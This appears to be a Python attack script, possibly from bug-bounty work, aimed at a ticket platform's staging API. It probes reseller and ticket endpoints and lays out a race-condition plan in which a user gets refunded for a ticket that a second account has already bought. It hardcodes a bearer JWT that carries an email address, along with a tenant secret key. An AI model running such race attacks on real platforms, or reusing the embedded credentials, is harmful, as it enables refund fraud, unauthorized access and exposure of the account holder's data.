"""
ELITE METHOD #3 — Resale Ownership Split-Brain

Hypothesis: Reselling API updates ownership before Order API finalizes invalidation.
This abuses eventual consistency between Trade and Core.

Attack Flow:
1. Own Ticket T
2. List T for resale
3. Buy T using second account
4. Before resale finalizes: attempt refund as original owner or second resale

VULNERABLE SIGNAL:
- Both users can act on same ticket
- Refund succeeds after resale
- Duplicate ownership windows
"""
import requests
import json
import time
from concurrent.futures import ThreadPoolExecutor

JWT_TOKEN = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6IkRNaEdmT2NPVDQ3ZUN3ekNOWHZLdGxHa3Q2OEIzTzBRIn0.eyJhdWQiOiJiZDQyNzlkYS03ZWE1LTQ3ZDAtODFlZS04M2U5NzI5YmQ5MTEiLCJleHAiOjE3NzA1Nzk1NjksImlhdCI6MTc3MDU3NTk2OSwiaXNzIjoibG9naW4uc3RhZ2luZy1lbnZpc28uaW8iLCJzdWIiOiI4ODU1Y2U0NS1iNzY0LTRhNDctOGQyYy1lNWIxYjIwZDViMWIiLCJqdGkiOiJmODVmZGIyMS1mM2Y3LTRiZGItYWMyYi05Y2I4MTk0ZmY2MDgiLCJhdXRoZW50aWNhdGlvblR5cGUiOiJQQVNTV09SRCIsInR0eSI6ImlkdCIsImVtYWlsIjoiZ2F1Y2hpaXlAaW50aWdyaXRpLm1lIiwiZW1haWxfdmVyaWZpZWQiOnRydWUsInByZWZlcnJlZF91c2VybmFtZSI6ImdhdWNoaWl5QGludGlncml0aS5tZSIsImF0X2hhc2giOiJpSHJ4Y1Jaa1JqRFBlRnh5UkFQZW9RIiwiY19oYXNoIjoiRE54NXZjc1hUNzZWaURxRnFya3JTUSIsImF1dGhfdGltZSI6MTc3MDU3NTk2OCwic2NvcGUiOiJvcGVuaWQgb2ZmbGluZV9hY2Nlc3MiLCJzaWQiOiI5OGRiNzg2MC1hNmY5LTRlNGQtOTk1My0xZDUyNDFkYWRlYTQiLCJ0aWQiOiI0ZGZiMjJkNi01YWMzLTQ4OTItYmZmMi02YWY2NjYwOGZkZTgiLCJndHkiOlsiYXV0aG9yaXphdGlvbl9jb2RlIl0sImxhc3ROYW1lIjoiVEVTVCIsImN1c3RvbTp0d29mYWN0b3IiOmZhbHNlLCJjdXN0b206c3NvX3RlbmFudGlkIjowLCJjdXN0b206dXNlcmlkIjoiOTE1MyIsImN1c3RvbTpsYW5ndWFnZSI6ImVuIiwiY3VzdG9tOmlkZW50aXR5cHJvdmlkZXJpZCI6MCwiZmlyc3ROYW1lIjoiR0FVQ0hJSVkiLCJjdXN0b206dGVuYW50aWQiOiIyNDU5IiwibmFtZSI6IkdBVUNISUlZIFRFU1QiLCJjdXN0b206cGVybWlzc2lvbnMiOiJcdTAwMDEifQ.MWxiymYIyapqeVqozRWRZ56fq4XZTShoOPRAQuVL2PA"

TENANT_KEY = "0L9t62StCEGkIW5mOu8JvQ=="
BASE = "https://api.staging-enviso.io"

def headers():
    return {
        'Authorization': f'Bearer {JWT_TOKEN}',
        'x-tenantsecretkey': TENANT_KEY,
        'Content-Type': 'application/json'
    }

def api_get(endpoint):
    try:
        resp = requests.get(f'{BASE}{endpoint}', headers=headers(), timeout=15)
        return resp.status_code, resp.text
    except Exception as e:
        return 0, str(e)

def api_post(endpoint, data=None):
    try:
        resp = requests.post(f'{BASE}{endpoint}', headers=headers(), json=data or {}, timeout=15)
        return resp.status_code, resp.text
    except Exception as e:
        return 0, str(e)

def discover_reselling_endpoints():
    """Discover reselling API endpoints"""
    print("=" * 70)
    print("PHASE 1: DISCOVERING RESELLING API ENDPOINTS")
    print("=" * 70)
    
    endpoints = [
        # Reseller Center API (accessible per Elite Method #1 test)
        '/resellercenterapi/v1/categories',
        '/resellercenterapi/v1/profiles?onlypartners=true',
        '/resellercenterapi/v1/partnership-requests?status=InDiscussion',
        '/resellercenterapi/v1/offer-requests?status=InDiscussion',
        '/resellercenterapi/v1/prebills?page=0&perpage=25',
        '/resellercenterapi/v1/terms',
        '/resellercenterapi/v1/settings/ticket-scan',
        '/resellercenterapi/v1/settings/reserved-order',
        '/resellercenterapi/v1/settings/privacy',
        
        # Reselling API (Direct Selling partner)
        '/resellingapi/v1/offers',
        '/resellingapi/v1/partners',
        '/resellingapi/v1/orders',
        
        # Ticket management
        '/ticketcenterapi/v1/tickets',
        '/ticketcenterapi/v1/tickets/transfer',
    ]
    
    accessible = {}
    
    for ep in endpoints:
        status, body = api_get(ep)
        if status == 200:
            accessible[ep] = body[:300]
            print(f"  [OK] {ep}: 200")
        elif status == 403:
            print(f"  [--] {ep}: 403 (restricted)")
        elif status == 404:
            print(f"  [--] {ep}: 404 (not found)")
        else:
            print(f"  [??] {ep}: {status}")
    
    return accessible

def analyze_resale_flow(accessible):
    """Analyze accessible endpoints for resale split-brain potential"""
    print("\n" + "=" * 70)
    print("PHASE 2: ANALYZING RESALE DATA FLOW")
    print("=" * 70)
    
    # Check offer requests - these are the resale listings
    if '/resellercenterapi/v1/offer-requests?status=InDiscussion' in accessible:
        print("\n  [FOUND] Offer requests endpoint accessible")
        print(f"  Data: {accessible['/resellercenterapi/v1/offer-requests?status=InDiscussion']}")
    
    # Check partnership requests
    if '/resellercenterapi/v1/partnership-requests?status=InDiscussion' in accessible:
        print("\n  [FOUND] Partnership requests endpoint accessible")
        print(f"  Data: {accessible['/resellercenterapi/v1/partnership-requests?status=InDiscussion']}")
    
    # Look for prebills (invoicing state)
    if '/resellercenterapi/v1/prebills?page=0&perpage=25' in accessible:
        print("\n  [FOUND] Prebills endpoint accessible")
        try:
            data = json.loads(accessible['/resellercenterapi/v1/prebills?page=0&perpage=25'])
            print(f"  Data: {json.dumps(data, indent=2)[:400]}")
        except:
            pass

def test_ownership_race():
    """Test for ownership race condition patterns"""
    print("\n" + "=" * 70)
    print("PHASE 3: OWNERSHIP RACE CONDITION TEST PATTERNS")
    print("=" * 70)
    
    print("""
  This attack requires two authenticated sessions (different users).
  
  ATTACK SCENARIO:
  
  T0: User A owns Ticket #123
  T1: User A lists Ticket #123 for resale via resellercenterapi
  T2: User B starts purchase of Ticket #123
  T3: RACE WINDOW - before ownership transfer completes:
      - User A: Attempts refund/cancel via ordercenterapi
      - User A: Attempts SECOND resale listing
      - User B: Attempts immediate resale
  T4: Check final state for:
      - Double ownership
      - Refund + valid ticket for B
      - Multiple resale listings
  
  ENDPOINTS TO MONITOR:
  - POST /resellercenterapi/v1/offer-requests (create resale)
  - POST /ordercenterapi/v1/orders/{id}/cancel (cancel/refund)
  - POST /ticketcenterapi/v1/tickets/transfer (ownership change)
  
  TIMING SENSITIVE: Race window is usually <1 second
  """)
    
    # Check if we can see any existing offer requests or transactions
    print("\n  Checking for existing transactions...")
    
    status, resp = api_get('/resellercenterapi/v1/offer-requests?status=InDiscussion&request-direction=Sent')
    print(f"  Outgoing offer requests: {status}")
    if status == 200:
        try:
            data = json.loads(resp)
            print(f"  Data: {json.dumps(data, indent=2)[:300]}")
        except:
            print(f"  Response: {resp[:200]}")
    
    status, resp = api_get('/resellercenterapi/v1/offer-requests?status=InDiscussion&request-direction=Received')
    print(f"  Incoming offer requests: {status}")
    if status == 200:
        try:
            data = json.loads(resp)
            print(f"  Data: {json.dumps(data, indent=2)[:300]}")
        except:
            print(f"  Response: {resp[:200]}")

def main():
    print("=" * 70)
    print("ELITE METHOD #3: RESALE OWNERSHIP SPLIT-BRAIN")
    print("=" * 70)
    print()
    print("Goal: Find eventual consistency bugs between Trade and Core")
    print()
    
    # Discover endpoints
    accessible = discover_reselling_endpoints()
    
    # Analyze flow
    analyze_resale_flow(accessible)
    
    # Test race conditions
    test_ownership_race()
    
    print("\n" + "=" * 70)
    print("SUMMARY & RECOMMENDATIONS")
    print("=" * 70)
    print(f"""
  Accessible reseller endpoints: {len(accessible)}
  
  TO FULLY TEST THIS ATTACK:
  1. You need TWO test accounts on the platform
  2. Account A creates a real order/ticket
  3. Account A lists for resale
  4. Account B purchases (or starts purchase)
  5. SIMULTANEOUSLY from Account A: attempt refund
  
  TOOLS NEEDED:
  - Burp Suite with Turbo Intruder for precise timing
  - Two browser sessions or curl with different JWTs
  
  SIGNALS TO LOOK FOR:
  - Both refund AND purchase succeed
  - Ticket appears in both accounts
  - Financial inconsistency (refund + paid != 0)
  """)

if __name__ == '__main__':
    main()
